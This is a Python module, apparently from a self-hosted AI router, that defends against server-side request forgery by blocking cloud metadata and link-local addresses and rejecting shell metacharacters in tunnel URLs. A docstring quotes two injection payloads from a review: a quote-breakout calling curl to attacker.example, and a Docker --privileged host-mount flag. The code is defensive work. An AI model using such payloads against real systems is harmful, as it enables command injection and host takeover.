"""Direct-mode SSRF guard (§11).

A direct-mode server's ``engine_url`` is operator-supplied and the router dials it
server-side, so an unchecked URL could pivot the router into internal networks or the
cloud instance-metadata endpoint. This module validates a URL before it is stored:

* the scheme must be ``http`` or ``https``;
* the URL must carry no credentials — no ``user:password@`` userinfo (#275);
* the URL must be one the transport can parse — the guard asks httpx, the same library that will
  later dial the URL, so nothing that cannot be dialed is stored as if it could (#260);
* the host must resolve (DNS-resolved IPs are checked, not just the literal string);
* every resolved address is tested against a block-list — and an IPv6 spelling that *carries* an IPv4
  address is tested as that IPv4, because that is what the socket dials (`_classification_address`,
  #946: `::ffff:169.254.169.254` and `2002:a9fe:a9fe::` used to read as public);

Two tiers of addresses are distinguished:

* **always blocked** — link-local (``169.254.0.0/16`` / ``fe80::/10``, which includes the
  ``169.254.169.254`` metadata endpoint), the Alibaba metadata address, AWS's IMDS-over-IPv6 address
  ``fd00:ec2::254`` (#262), unspecified, multicast and reserved ranges **except loopback**. These are
  never a legitimate engine target. The loopback exception is #302: ``is_reserved`` answers True for
  ``::1`` because CPython's reserved list starts at ``::/8``, which contains it, so without the
  exception an engine on the IPv6 loopback could not be saved whatever the policy says — and the
  reserved bands that stay here (``240.0.0.0/4``, the broadcast address, ``100::/64``, the rest of
  ``::/8``) are not engine targets either. The AWS address is worth calling out: it is a
  unique-local address, so ``is_private`` is True and the policy tier would otherwise *permit* it
  under the default ``allow_private_engine_urls=True`` — only the always-blocked set refuses it.
* **private / loopback** — ``10/8``, ``127/8``, ``172.16/12``, ``192.168/16``, ``::1``,
  ``fc00::/7``. Because this is a self-hosted router that dials your own engines, these
  are permitted by default (``allow_private_engine_urls=True``). Set that flag False to
  harden a hostile-admin / multi-tenant deployment, and they are rejected too.

Validation also **reports what the address means for the transport** (#284). Plain HTTP to an
address outside the private/loopback tier carries prompts, answers and the engine's API key in the
clear across the public internet, so the guard hands back an :class:`EngineUrlVerdict` that the save
surfaces store as ``Server.insecure_transport`` and badge. That is a warning, never a refusal:
dialing a public engine over HTTP is a legitimate choice for a deployment that terminates TLS on
its own leg, and refusing it would break those operators.

Callers translate the raised :class:`ValueError` into the right surface (REST ``422``,
SSR flash, or a skipped import row).

The **address** half of this guard is not save-only: a stored host can move underneath its row, so
:func:`engine_address_violation` re-asks it for every direct server on each health cycle (#289) and
takes a server out of rotation when today's answer is somewhere policy forbids. The rest of what this
function refuses — credentials (#275), a URL the transport cannot parse (#260) — is a defect in the
stored string rather than in DNS, and stays a save-time refusal.
"""
from __future__ import annotations

import ipaddress
import re
import socket
from dataclasses import dataclass
from urllib.parse import urlparse

import httpx

from ..logging_config import get_logger

# Addresses that are never a legitimate inference-engine target, regardless of policy.
_ALWAYS_BLOCK_NETS = [
    ipaddress.ip_network("169.254.0.0/16"),  # IPv4 link-local (incl. cloud metadata)
    ipaddress.ip_network("fe80::/10"),  # IPv6 link-local
    ipaddress.ip_network("224.0.0.0/4"),  # IPv4 multicast
    ipaddress.ip_network("ff00::/12"),  # IPv6 multicast
    ipaddress.ip_network("0.0.0.0/8"),  # "this" network
]
_ALWAYS_BLOCK_IPS = {
    ipaddress.ip_address("100.100.100.200"),  # Alibaba Cloud metadata
    ipaddress.ip_address("::"),  # IPv6 unspecified
    # AWS's IMDS over IPv6, the counterpart of 169.254.169.254 on a Nitro instance in an
    # IPv6-enabled subnet (#262). AWS documents this one address rather than a range, so this is the
    # one address — not a subnet that would also swallow a site's own unique-local engines. It
    # matters precisely because it is a ULA address: `is_private` is True, so the policy tier
    # *permits* it under the default `allow_private_engine_urls=True`, and only this set refuses it.
    ipaddress.ip_address("fd00:ec2::254"),
}


def _embedded_ipv4(ip: ipaddress.IPv6Address) -> ipaddress.IPv4Address | None:
    """The IPv4 address carried *inside* an IPv6 one, or None when it carries none.

    Two forms do this, and both are dialable by a router that classifies the literal it was given:

    * **IPv4-mapped** (`::ffff:a.b.c.d`). glibc routes these to the IPv4 destination, so
      `http://[::ffff:169.254.169.254]/` really asks for the metadata endpoint while — measured —
      `is_link_local` and `is_reserved` both answer False on the v6 form, because Python tests the
      v6 constants and `::ffff:0:0/104` is neither link-local nor reserved there. Only the
      `is_private` half happens to catch it, and that is the tier the default policy *permits*.
    * **6to4** (`2002:xxxx:xxxx::`). Bits 16..47 are an IPv4 address, and packets reach it through
      the anycast relay `192.88.99.1`, which forwards them to that embedded address — so a deployment
      with a relay can be pivoted into `2002:a9fe:a9fe::` (= 169.254.169.254) the same way.

    **Teredo (`2001::/32`) is deliberately not normalised.** Its embedded fields name the tunnel's
    server and peer, not the destination the socket is opened to: the packet goes to a Teredo relay.
    Calling `2001::x` "the private address inside it" would be an invented answer, and refusing it
    would be a policy the router has not measured. Nothing in this function guesses.
    """
    value = int(ip)
    if value >> 112 == 0x2002:  # 6to4: the next 32 bits are the embedded IPv4
        return ipaddress.IPv4Address((value >> 80) & 0xFFFFFFFF)
    return None


def _classification_address(
    ip: ipaddress.IPv4Address | ipaddress.IPv6Address,
) -> ipaddress.IPv4Address | ipaddress.IPv6Address:
    """What this module's tiers should be asked about (#946).

    One choke point, because `ipaddress` does not treat a v6 address that contains a v4 one as equal
    to it: `ip_address("::ffff:100.100.100.200") == ip_address("100.100.100.200")` is False, so the
    always-blocked-by-name set (the Alibaba metadata endpoint) and the IPv4 net list
    (`0.0.0.0/8`, `169.254.0.0/16`) never matched the mapped form, and `_private_or_loopback` read
    the v6 constants instead of the address the socket actually dials. Classifying the embedded
    address makes the mapped spelling and the plain IPv4 one the same decision, which is what the
    guard has always meant.
    """
    if ip.version == 6:
        mapped = ip.ipv4_mapped
        if mapped is not None:
            return mapped
        embedded = _embedded_ipv4(ip)
        if embedded is not None:
            return embedded
    return ip


def _describe(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> str:
    """The address a tier decision was made on, naming the spelling it came from when they differ.

    An operator reading "blocked address (169.254.169.254)" about a URL they typed as
    `[::ffff:169.254.169.254]` would think the guard had matched the wrong host. Both spellings are
    in the sentence for exactly as long as they differ.
    """
    checked = _classification_address(ip)
    if checked == ip:
        return str(ip)
    return f"{checked}, embedded in {ip}"


def _always_blocked(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
    if ip in _ALWAYS_BLOCK_IPS:
        return True
    # `is_reserved` is a trap on IPv6, so loopback is carved out of it (#302). CPython's IPv6
    # reserved list begins at `::/8` — IANA's "Current Internet" band — and that block contains the
    # loopback address `::1`. Since this tier is tested first, an engine bound to the IPv6 loopback
    # could not be saved at all even with `allow_private_engine_urls=True`, `http://ip6-localhost:…`
    # (a name in every Debian and Ubuntu `hosts` file) was refused with a message about metadata
    # ranges, and #277's revocation switch could not see the row because the switch never owns an
    # address in this tier. The carve-out is loopback-only: the reserved bands nobody would dial as
    # an engine — `240.0.0.0/4`, the broadcast address, `100::/64`, the rest of `::/8` — stay here.
    if ip.is_reserved and not ip.is_loopback:
        return True
    if ip.is_unspecified or ip.is_multicast or ip.is_link_local:
        return True
    return any(ip in net for net in _ALWAYS_BLOCK_NETS)


def _private_or_loopback(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> bool:
    return ip.is_private or ip.is_loopback


def _address_tier(ip: ipaddress.IPv4Address | ipaddress.IPv6Address) -> str:
    """Which tier an resolved address belongs to: `blocked`, `private`, or `public`.

    One classifier for both entry points in this module, so the save-time refusal and #277's
    policy question ("is this stored URL violating the private-address switch?") can never
    disagree about what an address is.

    The classification is asked of `_classification_address`, not of the literal: a v6 spelling that
    carries a v4 address has to be judged as that v4 address, or `::ffff:0.0.0.5` is permitted where
    `0.0.0.5` is refused (#946). Every caller in this module goes through here, so the normalisation
    is one rule rather than four.
    """
    ip = _classification_address(ip)
    if _always_blocked(ip):
        return "blocked"
    if _private_or_loopback(ip):
        return "private"
    return "public"


@dataclass(frozen=True)
class EngineUrlVerdict:
    """What the save-time guard learned while it resolved a direct-mode engine URL.

    Returned by :func:`validate_engine_url` so the answer about the address — which the guard has
    already paid a DNS lookup for — survives the call instead of being discarded (#284). A URL that
    fails validation raises, so a verdict always describes a URL the router is willing to dial.

    ``public`` is the guard's own policy-tier classification inverted: an address that is *not*
    private or loopback. Reusing that tier rather than a second definition of "internal" keeps the
    badge and the SSRF rule describing the same row — an engine the guard treats as someone's LAN is
    not warned about, and one it treats as external is.
    """

    scheme: str
    host: str
    public: bool

    @property
    def insecure_transport(self) -> bool:
        """Plain HTTP to a public address: the prompt, the answer and the engine key ride in the clear."""
        return self.scheme != "https" and self.public


def note_insecure_transport(server_name: str, verdict: EngineUrlVerdict, *, carries_key: bool) -> None:
    """Log once, at save, that a direct row dials a public engine over plain HTTP (#284).

    Not per request: the exposure is a property of the row as saved, and a warning line on every
    proxied call would bury the rest of the log. The host is named rather than the whole URL because
    the URL is copied into exports and audit rows; nothing here repeats it.
    """
    if not verdict.insecure_transport:
        return
    # Fetched per call rather than held at module level: `configure_logging()` caches bound loggers
    # and the app's lifespan re-runs it on every start (`admin/login_guard.py` documents that trap).
    get_logger("proxy").warning(
        "engine_url_insecure",
        server=server_name,
        host=verdict.host,
        scheme=verdict.scheme,
        carries_engine_key=carries_key,
    )


def validate_engine_url(url: str, *, allow_private: bool = True) -> EngineUrlVerdict:
    """Validate a direct-mode engine URL. Raises :class:`ValueError` if unsafe.

    ``allow_private`` mirrors ``Settings.allow_private_engine_urls``: when True (the
    default for a self-hosted router) private / loopback targets are permitted; when
    False they are rejected. Always-blocked ranges are rejected either way.

    On success it returns an :class:`EngineUrlVerdict` describing the scheme and whether the host
    resolved outside the private/loopback tier (#284) — the save surfaces store that as
    ``Server.insecure_transport`` so the badge needs no DNS lookup at render time.

    This is a **save-time** guard, so a row written before it refused something keeps working
    unchanged — the router still dials it, and discovery and the edit record report its URL without
    the credentials (#275). Re-saving that row is what removes the stored password.
    """
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https"):
        raise ValueError(
            f"engine_url scheme must be http or https (got {parsed.scheme or 'none'})"
        )
    # Credentials in a URL are a stored password (#275). `urlparse` puts userinfo in
    # `username`/`password` and `hostname` silently drops it, so the host checks below never saw it,
    # and httpx then sent it as Basic auth on every proxied request. From there the string is copied
    # into the database, the config export operators paste into git and issue trackers, the server's
    # edit record, a notification payload, and httpx's own request-line log. Nothing here can mask a
    # password that is already stored, so the honest place to refuse it is the door: the three save
    # surfaces (REST create/PATCH, the SSR form, the config import) all call this, with no new call
    # site. The engine's own credential has a proper channel — the API key field, encrypted at rest.
    if parsed.username or parsed.password:
        raise ValueError(
            "engine_url must not carry credentials; set an engine API key instead"
        )
    host = parsed.hostname
    if not host:
        raise ValueError("engine_url must include a host")

    # The guard and the transport have to speak the same parser (#260). This guard resolved the
    # host with glibc, which reads a leading-zero component as octal — `http://0177.0.0.1:1/v1`
    # resolved to `127.0.0.1`, looked like a permitted private target, and the row was stored. The
    # create then ran its first health check, `transport.build_client` handed the same string to
    # httpx, and httpx refused to parse it (`Invalid IPv4 address: '0177.0.0.1'`) outside discovery's
    # failure path: the caller got a 500 for what was a bad argument, and an unreachable row stayed
    # in the list. Parsing with `httpx.URL` here means anything the router cannot dial is a 422
    # before the row exists.
    try:
        httpx.URL(url)
    except httpx.InvalidURL as exc:
        raise ValueError(f"engine_url is not a URL the router can dial: {exc}") from exc

    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        raise ValueError(f"engine_url host does not resolve: {host}") from exc
    if not infos:
        raise ValueError(f"engine_url host does not resolve: {host}")

    for info in infos:
        ip = ipaddress.ip_address(info[4][0])
        tier = _address_tier(ip)
        if tier == "blocked":
            raise ValueError(
                f"engine_url resolves to a blocked address ({_describe(ip)}); internal or "
                "metadata ranges cannot be used as an engine target"
            )
        if tier == "private" and not allow_private:
            raise ValueError(
                f"engine_url resolves to a private/loopback address ({_describe(ip)}); "
                "set BUNCHA_AI_ALLOW_PRIVATE_ENGINE_URLS=true to permit self-hosted engines"
            )

    # #284: the transport may dial any of the addresses this host resolves to, so a single answer
    # outside the private tier is enough for a request to leave the machine in the clear.
    public = any(_address_tier(ipaddress.ip_address(info[4][0])) == "public" for info in infos)
    return EngineUrlVerdict(scheme=parsed.scheme, host=host, public=public)


# What a string destined for a pasted command may not contain (#951): whitespace, the quoting and
# expansion characters a shell acts on, and the control bytes a terminal obeys rather than displays.
# These are the characters that end a quoted argument or begin a new flag. Named rather than inlined
# because two artifacts are built this way and must agree on the set: the tunnel agent's `docker run`
# (`validate_tunnel_engine_url` below), and the client-config snippets, whose Claude Code card prints
# `export ANTHROPIC_BASE_URL=<base>` with no quotes around it (#952).
URL_SHELL_UNSAFE = re.compile(r"[\s\"'`$\\;|&<>()\x00-\x1f\x7f]")


def validate_tunnel_engine_url(url: str) -> None:
    """Shape-check a **tunnel** server's engine URL (#951). Raises :class:`ValueError`.

    This router never dials that string: the agent on the inference host does, so loopback is the normal
    value and :func:`validate_engine_url` — whose whole job is what *this process* may connect to — has
    nothing to say about it. Validation therefore ran only on direct rows, and the review found both a
    quote-breakout payload (`http://127.0.0.1:8000" ; curl https://attacker.example/x #`) and a
    Docker-flag payload (`x" --privileged -v /:/host "`) accepted for a tunnel row.

    So this asks shape questions only: an http(s) URL with a host, no credentials (#275's rule, which has
    no excuse on a row this router never dials either), something httpx could parse if it ever were dialled
    (#260), and none of the characters a shell would act on. **No DNS lookup** — the answer belongs to the
    inference host, and resolving it here would also put a name the caller controls through this machine's
    resolver for a URL this machine never connects to.

    A row written before this guard existed is left alone: the agent dials whatever it was given, and
    re-saving is what brings the row into shape, exactly as the direct guard above grandfathers.
    """
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https"):
        raise ValueError(
            f"engine_url scheme must be http or https (got {parsed.scheme or 'none'})"
        )
    if parsed.username or parsed.password:
        raise ValueError(
            "engine_url must not carry credentials; set an engine API key instead"
        )
    if not parsed.hostname:
        raise ValueError("engine_url must include a host")
    if URL_SHELL_UNSAFE.search(url):
        raise ValueError(
            "engine_url must not contain whitespace, quotes or shell metacharacters: this value is "
            "written into the agent command an operator copies off the page and pastes into a shell"
        )
    try:
        httpx.URL(url)
    except httpx.InvalidURL as exc:
        raise ValueError(f"engine_url is not a URL the agent can dial: {exc}") from exc


def policy_violation(url: str) -> str | None:
    """#277: does this stored URL break **the private-address switch**, and on which address?

    Narrower on purpose than :func:`validate_engine_url`. That guard answers "may this URL be
    saved", so it also refuses a missing scheme, a URL with credentials (#275), an address the
    transport cannot parse (#260), a host that does not resolve, and the always-blocked metadata
    tier. None of those is the switch's doing: a row that fails one of them was refused at save time
    whatever `allow_private_engine_urls` says, and blaming the switch for its being taken out of
    rotation would tell the owner a falsehood about why their machine went dark.

    So this answers exactly one question — is a resolved address in the private/loopback tier — and
    returns None for anything it cannot classify, including a host that no longer resolves. A row
    whose DNS answer is gone is unreachable for a reason the health loop already reports.

    A hostname is resolved here, which is the same lookup the save-time guard performs and the same
    lookup #289's health-cycle pass performs to answer the wider question — neither runs on the dial
    path. This one runs on a settings write.
    """
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or parsed.username or parsed.password:
        return None
    host = parsed.hostname
    if not host:
        return None
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)
    except socket.gaierror:
        return None
    for info in infos:
        ip = ipaddress.ip_address(info[4][0])
        if _address_tier(ip) == "private":
            return f"resolves to a private or loopback address ({_describe(ip)})"
    return None


def notification_target_verdict(
    url: str, *, refuse_unresolved: bool = True, allow_private: bool = True,
) -> str | None:
    """#683: why this account-written notification target cannot be dialled, or None when it can.

    The narrowest of the three questions this module answers, and the one whose **author** changed.
    Notification URLs have never been under the SSRF guard, and the recorded reason
    (`settings_runtime.validate_notify_url`) is that the person typing them is the operator who owns the
    deployment — which is why a LAN Gotify is permitted and #277's switch does not govern it. #683 puts
    ordinary accounts in that seat, a situation the exemption did not contemplate, so an
    account-authored target gets the one tier no policy has ever permitted crossing: the always-blocked
    set (#260/#262 — link-local, the cloud metadata endpoints, reserved bands).

    The private/loopback tier is governed by ``allow_private`` (the caller passes
    ``allow_private_engine_urls`` for account channels, #1011): off refuses private and loopback
    targets, while the always-blocked tier is refused whatever the switch says. The deployment-wide
    Gotify URL keeps the default True — it is the operator's own target and answered separately
    (#955).

    Unlike `policy_violation` — which answers only about the private tier and returns None for anything
    it cannot classify — this refuses a host that does not resolve. That difference is the #390 lesson:
    a target saved with a typo'd host delivers nothing and looks healthy, so the door that accepts the
    string says so while the person is still looking at the form. The lookup runs on a settings write,
    like the save-time engine guard, and never on the dial path.

    ``refuse_unresolved`` is False for the deployment-wide Gotify URL (#955), where that same question
    is already answered elsewhere and answered better: `notify/providers.py`'s `gotify_url_problems`
    names a target that cannot be reached on the card and on the save that wrote it, deliberately as a
    warning rather than a refusal, because a Gotify container whose DNS arrives late is an ordinary
    deployment. Making it a refusal here would refuse an unrelated Save on a transient lookup failure.
    The always-blocked tier is refused either way: the review's M5 finding was that this URL was never
    passed through this function, so `http://169.254.169.254/` was a legal Gotify target for anyone
    holding an admin token, and `send_gotify_message` would post the stored app token there.
    """
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or parsed.username or parsed.password:
        return None
    host = parsed.hostname
    if not host:
        return None
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        if not refuse_unresolved:
            return None
        return f"the host {host} does not resolve ({exc.strerror or 'lookup failed'}), so nothing could be delivered to it"
    if not infos:
        if not refuse_unresolved:
            return None
        return f"the host {host} does not resolve, so nothing could be delivered to it"
    for info in infos:
        ip = ipaddress.ip_address(info[4][0])
        tier = _address_tier(ip)
        if tier == "blocked":
            return (
                f"{host} resolves to {_describe(ip)}, which is in the always-blocked set (link-local, "
                "cloud metadata and reserved ranges are never a notification target)"
            )
        if tier == "private" and not allow_private:
            return (
                f"{host} resolves to {_describe(ip)}, which is a private or loopback address and "
                "allow_private_engine_urls is off"
            )
    return None


def notification_delivery_verdict(
    url: str, *, allow_private: bool,
) -> tuple[str, str] | None:
    """Re-resolve an account notification target before connecting (#1011).

    Returns ``(kind, sentence)`` or None: ``resolve`` when the lookup fails, ``blocked`` for the
    always-blocked tier, and ``private`` for a private/loopback answer while
    ``allow_private_engine_urls`` is off. The save-time check is not trusted for the dial: DNS can
    move between the two, so the send path asks again before opening the connection (and the caller
    records the refusal rather than silently dropping an alert).
    """
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or parsed.username or parsed.password:
        return None
    host = parsed.hostname
    if not host:
        return None
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        return ("resolve", f"the host {host} does not resolve ({exc.strerror or 'lookup failed'})")
    if not infos:
        return ("resolve", f"the host {host} does not resolve")
    for info in infos:
        ip = ipaddress.ip_address(info[4][0])
        tier = _address_tier(ip)
        if tier == "blocked":
            return (
                "blocked",
                f"{host} resolves to {_describe(ip)}, which is in the always-blocked set "
                "(link-local, cloud metadata and reserved ranges are never a notification target)",
            )
        if tier == "private" and not allow_private:
            return (
                "private",
                f"{host} resolves to {_describe(ip)}, which is a private or loopback address and "
                "allow_private_engine_urls is off",
            )
    return None


def peer_address_violation(
    ip: ipaddress.IPv4Address | ipaddress.IPv6Address, *, allow_private: bool,
) -> str | None:
    """Why a socket already connected to ``ip`` must be refused, or None when it may be kept (#1011).

    The delivery transport asks this **after** the socket exists, which is the difference from
    :func:`notification_delivery_verdict`: two lookups are two questions to the same resolver, and a
    resolver can answer them differently. A connected socket has one answer, and it is the address the
    alert would actually travel to, so this is the version that can enforce anything.

    It lives beside the tiers rather than in the notify module because it is the same classifier the
    save-time guard, the engine dial and #946's mapped-IPv6 normalisation all use: a fourth opinion of
    what `169.254.169.254` is would be the bug.

    ``allow_private`` is the caller's rule for this dial — an account's channel passes
    ``allow_private_engine_urls``, the deployment-wide Gotify URL passes True (#955's exemption). The
    always-blocked tier is refused whatever the switch says (#260/#262).
    """
    tier = _address_tier(ip)
    if tier == "blocked":
        return (
            f"{_describe(ip)} is in the always-blocked set (link-local, cloud metadata and reserved "
            "ranges are never a notification target)"
        )
    if tier == "private" and not allow_private:
        return (
            f"{_describe(ip)} is a private or loopback address and allow_private_engine_urls is off"
        )
    return None


@dataclass(frozen=True)
class EngineAddressVerdict:
    """#289: the one address in a stored engine URL that today's DNS puts outside the policy.

    Returned by :func:`engine_address_verdict` rather than as a bare string because two callers need
    two different things out of the same lookup: the health pass wants a sentence for the card and the
    notification, and an enable needs to know **which** rule it is enforcing — an always-blocked answer
    cannot be fixed by the switch while a private one can, and sending the operator to the wrong
    control is worse than sending them to no control.

    ``tier`` is :func:`_address_tier`'s vocabulary restricted to the two answers that are violations:
    ``blocked`` for the always-blocked set, ``private`` for the private tier while the switch forbids
    it. An address the policy permits produces no verdict at all, which is the common case.
    """

    tier: str
    address: str
    # The spelling the resolver actually returned, when it differs from `address` (#946). A card that
    # says "blocked address (169.254.169.254)" about a URL typed as `[::ffff:169.254.169.254]` reads
    # like the guard matched the wrong host, so the literal is kept beside the classified answer.
    literal: str | None = None

    @property
    def shown(self) -> str:
        return self.address if self.literal is None else f"{self.address} (mapped from {self.literal})"

    @property
    def reason(self) -> str:
        if self.tier == "blocked":
            return f"resolves to a blocked address ({self.shown})"
        return f"resolves to a private or loopback address ({self.shown})"


@dataclass(frozen=True)
class EngineAddressCheck:
    """One resolution of a stored engine URL: its policy verdict and whether the answer was public-tier.

    ``public`` is True only when every address the host resolved to was in the public tier — the
    fact #1037 stores on the Server row so its connections can be range-checked again at dial time.
    A failed lookup, malformed URL or empty answer is neither public nor a verdict.
    """

    verdict: EngineAddressVerdict | None
    public: bool


def engine_address_check(url: str, *, allow_private: bool = True) -> EngineAddressCheck:
    """Resolve ``url`` once and return both its policy verdict (#289) and public-tier fact (#1037)."""
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or parsed.username or parsed.password:
        return EngineAddressCheck(None, False)
    host = parsed.hostname
    if not host:
        return EngineAddressCheck(None, False)
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    try:
        infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)
    except socket.gaierror:
        return EngineAddressCheck(None, False)
    verdict: EngineAddressVerdict | None = None
    any_address = False
    all_public = True
    for info in infos:
        any_address = True
        ip = ipaddress.ip_address(info[4][0])
        tier = _address_tier(ip)
        checked = _classification_address(ip)
        literal = str(ip) if checked != ip else None
        if tier != "public":
            all_public = False
        if verdict is None and tier == "blocked":
            verdict = EngineAddressVerdict(tier="blocked", address=str(checked), literal=literal)
        elif verdict is None and tier == "private" and not allow_private:
            verdict = EngineAddressVerdict(tier="private", address=str(checked), literal=literal)
    return EngineAddressCheck(verdict, any_address and all_public)


def engine_address_verdict(url: str, *, allow_private: bool = True) -> EngineAddressVerdict | None:
    """#289: does this stored URL resolve, **right now**, somewhere the router must not dial?

    :func:`policy_violation` answers one narrow question for #277's switch — is an address in the
    private/loopback tier — and says nothing about the always-blocked set on purpose, because the
    switch did not stop that address and telling an owner it did would be a falsehood about why their
    machine went dark. This is the wider question, and until now nothing asked it after the save: a
    row stored while its host resolved somewhere permitted stays stored, and the host can then move
    underneath it. The shape the ticket was written about is a name that used to be somebody's LAN and
    now answers with the link-local metadata range, or with an address the operator never approved —
    the router keeps dialing it, and only the save-time guard ever knew it was bad.

    So both tiers are answered together here, with the switch's current value as the only input beyond
    today's lookup, through the same :func:`_address_tier` the save path uses: the health cycle and the
    door cannot disagree about what an address is.

    A lookup that fails is **not** a verdict, exactly as above: DNS going away is an availability event
    the health loop already reports (`health_probe_failed` leading to `degraded`), and calling it a
    policy failure would take engines dark over a transient resolver outage. A malformed URL is None
    too — its scheme, its credentials (#275) and its parseability (#260) belong to the save-time
    refusal, and a row already in the database cannot be blamed on its address.
    """
    return engine_address_check(url, allow_private=allow_private).verdict


def engine_address_violation(url: str, *, allow_private: bool = True) -> str | None:
    """The same answer as :func:`engine_address_verdict`, in the one sentence a card or log prints."""
    verdict = engine_address_verdict(url, allow_private=allow_private)
    return None if verdict is None else verdict.reason
